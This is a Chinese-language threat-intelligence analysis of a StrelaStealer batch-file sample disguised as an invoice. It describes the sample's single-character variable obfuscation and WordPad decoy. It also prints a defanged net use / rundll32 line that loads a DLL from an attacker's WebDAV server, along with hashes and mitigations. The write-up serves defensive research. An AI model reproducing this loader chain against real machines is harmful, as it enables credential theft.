# [sample] Windows_202605_StrelaStealer_SingleCharSetAssembly_BAT_ed6b2cd3（2026-05-21 假发票批处理 27080313862625729912.bat：单字符环境变量拼装与 WebDAV 远程 DLL 投递实样）

* **攻击类型**：其他用户行为诱骗 · 批处理单字符环境变量混淆与 WebDAV 远程 DLL 投递（Initial Access / Execution / Defense Evasion）
* **活跃时间与地区**：2026-05-21 首次捕获（MalwareBazaar 归档，标签 `bat, StrelaStealer`） · 面向 Windows 桌面终端（原档案关联欧洲假发票主题投递场景）；具体受害人数、感染规模与涉案金额未披露
* **涉事软件与样本**：原始交付文件名 `27080313862625729912.bat`（纯文本批处理，体积 `2,150` 字节，`3` 行） · 恶意家族标注 `StrelaStealer`（`StrelaStealer-SetObf-BAT`） · 前台视觉分散进程 `wordpad` · 远端 WebDAV 载荷路径（已去活）：`\\45[.]9[.]74[.]32@8888\davwwwroot\1995[.]dll`（导出入口 `entry`） · 样本 SHA-256：`ed6b2cd3afe953fa26bd5665bc1c4299e75a654156cbc3e06bad9f814bed789f`（加密归档 ZIP SHA-256：`3be8c2ad4740ca727dfda000f5934d68c12a88062fad81f5d1164a81480ff0c2`，体积 `775` 字节） · 本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/StrelaStealer-SetObf-BAT_ed6b2cd3afe9_ed6b2cd3afe953fa26bd5665bc1c4299e75a654156cbc3e06bad9f814bed789f.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/StrelaStealer-SetObf-BAT_ed6b2cd3afe953fa.bat`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：纯数字命名附件投递与单字符变量静态掩护

* **行为序列与强迫交互**：
  1. 攻击者以纯数字编号命名投递 `27080313862625729912.bat`（原档案关联假发票 ZIP 附件社工投递场景）。
  2. 脚本首行定义 `36` 组 `set labz*=<单字符>` 环境变量（映射 `a–z` 与 `0–9`），使静态文件内容中完全不出现 `powershell`、`net use` 或 `rundll32` 等明文命令词，以此规避基于字面量关键词的网关拦截；脚本自身不含假密码框或登录界面控件。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（本地 `.bat` 实体为命令行脚本，不含界面提示语）。

#### 阶段 2：用户双击触发与写字板前台视觉分散

* **行为序列与强迫交互**：
  1. 受害者双击运行批处理后，`cmd.exe` 加载全部环境变量映射表。
  2. 第 2 行经变量展开执行 `color f0` 并调用 `start wordpad` 在前台弹出系统写字板窗口，利用常规办公组件启动表象分散用户注意力。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 3：隐藏终端挂载裸 IP WebDAV 共享并加载远程 DLL 导出

* **行为序列与强迫交互**：
  1. 第 3 行拼装出隐藏窗口执行的 PowerShell 命令，通过 `net use` 挂载远端裸 IP 的 WebDAV 目录 `\\45[.]9[.]74[.]32@8888\davwwwroot\`（借 8888 端口传输以绕开常见的 445/SMB 端口封锁）。
  2. 随后调用 `rundll32` 直接加载远程共享目录中的 `1995[.]dll` 并触发其导出函数 `entry`。
  3. 静态边界说明：MalwareBazaar 情报将该样本归属为 `StrelaStealer`（该家族常窃取 Outlook/Thunderbird 邮箱账号密码），但当前 `2,150` 字节本地 `.bat` 实样仅含引导加载链，远端 `1995[.]dll` 本体及凭据窃取细节未随单包落盘。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **单字符环境变量字典拼装与脱敏结构锚点（提取自本地实样 `ed6b2cd3...bat`）**：
  * 样本共 `3` 行（魔数 `0x73657420`，即 `set `），通过随机 10 字母变量名拆分字母表并在行末组合执行（以下仅展示脱敏非可运行结构摘要）：
```text
Line 1 (变量字典): 36 组 set labz<6位随机字母>=<单字符> 映射 (覆盖 a–z 与 0–9，如 labzfsjwck=s, labzfduofs=l)
Line 2 (前台掩护): color f0 && start wordpad
Line 3 (远程挂载与加载, 已去活): hidden powershell -> net use \\45[.]9[.]74[.]32@8888\davwwwroot\ ; rundll32 \\45[.]9[.]74[.]32@8888\davwwwroot\1995[.]dll,entry
```
* **混淆对抗架构与防御缓解**：
  * **架构原理（执行 / 防御规避）**：利用批处理单字符环境变量替换消除敏感命令字面量，结合前台启动合法组件（`wordpad`）与 `@8888` 远程 WebDAV DLL 直接加载，避免载荷二进制落盘。
  * **防御缓解措施**：在邮件网关与终端阻断外源压缩包内 `.bat` 脚本直接执行；对批处理中密集 `set <var>=<单字符>` 赋值链先做静态变量展开后再行检测，并拦截 `cmd.exe`/`powershell.exe` 挂载外部 WebDAV IP 后调用 `rundll32` 的行为链。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无独立外部网页报告（本篇依据原样本归档记录及本地落盘实样静态核验整理）。
* **真实下载样本**：
  * **MalwareBazaar 样本归档**：[https://bazaar.abuse.ch/sample/ed6b2cd3afe953fa26bd5665bc1c4299e75a654156cbc3e06bad9f814bed789f/](https://bazaar.abuse.ch/sample/ed6b2cd3afe953fa26bd5665bc1c4299e75a654156cbc3e06bad9f814bed789f/)
  * **完整 SHA-256**：`ed6b2cd3afe953fa26bd5665bc1c4299e75a654156cbc3e06bad9f814bed789f`（`2,150` 字节；加密归档 ZIP SHA-256：`3be8c2ad4740ca727dfda000f5934d68c12a88062fad81f5d1164a81480ff0c2`，体积 `775` 字节）
  * **本地样本总库路径**：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/raw_archives/StrelaStealer-SetObf-BAT_ed6b2cd3afe9_ed6b2cd3afe953fa26bd5665bc1c4299e75a654156cbc3e06bad9f814bed789f.zip`；`样本总库_All_Samples/05_APT与其他_APT_and_Other/Windows/malicious_samples/payloads/StrelaStealer-SetObf-BAT_ed6b2cd3afe953fa.bat`
  * **关联本地历史归档路径**：`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\ed6b2cd3afe953fa\ed6b2cd3afe953fa26bd5665bc1c4299e75a654156cbc3e06bad9f814bed789f.bat`；`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\raw\ed6b2cd3afe953fa26bd5665bc1c4299e75a654156cbc3e06bad9f814bed789f.zip`
